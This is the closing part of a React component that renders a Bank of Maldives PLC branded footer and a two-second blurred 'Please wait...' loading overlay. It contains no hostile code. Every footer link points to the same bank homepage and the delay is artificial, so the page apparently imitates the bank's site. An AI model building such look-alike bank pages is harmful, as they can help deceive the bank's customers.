        <div className="flex flex-wrap items-center justify-center gap-x-3 gap-y-1 text-[11px] sm:text-[12px] text-white/90 font-medium mb-1 drop-shadow-sm">
          <a
            href="https://www.bankofmaldives.com.mv"
            target="_blank"
            rel="noopener noreferrer"
            className="hover:text-white hover:underline transition-colors"
          >
            Terms of Use
          </a>
          <span>•</span>
          <a
            href="https://www.bankofmaldives.com.mv"
            target="_blank"
            rel="noopener noreferrer"
            className="hover:text-white hover:underline transition-colors"
          >
            FAQ
          </a>
          <span>•</span>
          <a
            href="https://www.bankofmaldives.com.mv"
            target="_blank"
            rel="noopener noreferrer"
            className="hover:text-white hover:underline transition-colors"
          >
            Privacy Policy
          </a>
        </div>
        <p className="text-[10px] sm:text-[11px] text-white/75 drop-shadow-sm">
          © {new Date().getFullYear()} Bank of Maldives PLC. All rights reserved.
        </p>
      </footer>

      {/* 2-Second Blurred Loading Overlay on Transitions */}
      {isScreenLoading && (
        <div className="fixed inset-0 z-50 flex items-center justify-center bg-black/45 backdrop-blur-md animate-in fade-in duration-200">
          <div className="flex flex-col items-center gap-3">
            <div
              className="w-[46px] h-[46px] rounded-full border-[3.5px] animate-spin"
              style={{
                borderColor: "rgba(228, 50, 55, 0.2)",
                borderTopColor: BML_PRIMARY_RED,
              }}
            />
            <span className="text-white text-[13px] font-semibold tracking-wide drop-shadow-sm">
              Please wait...
            </span>
          </div>
        </div>
      )}
    </div>
  )
}
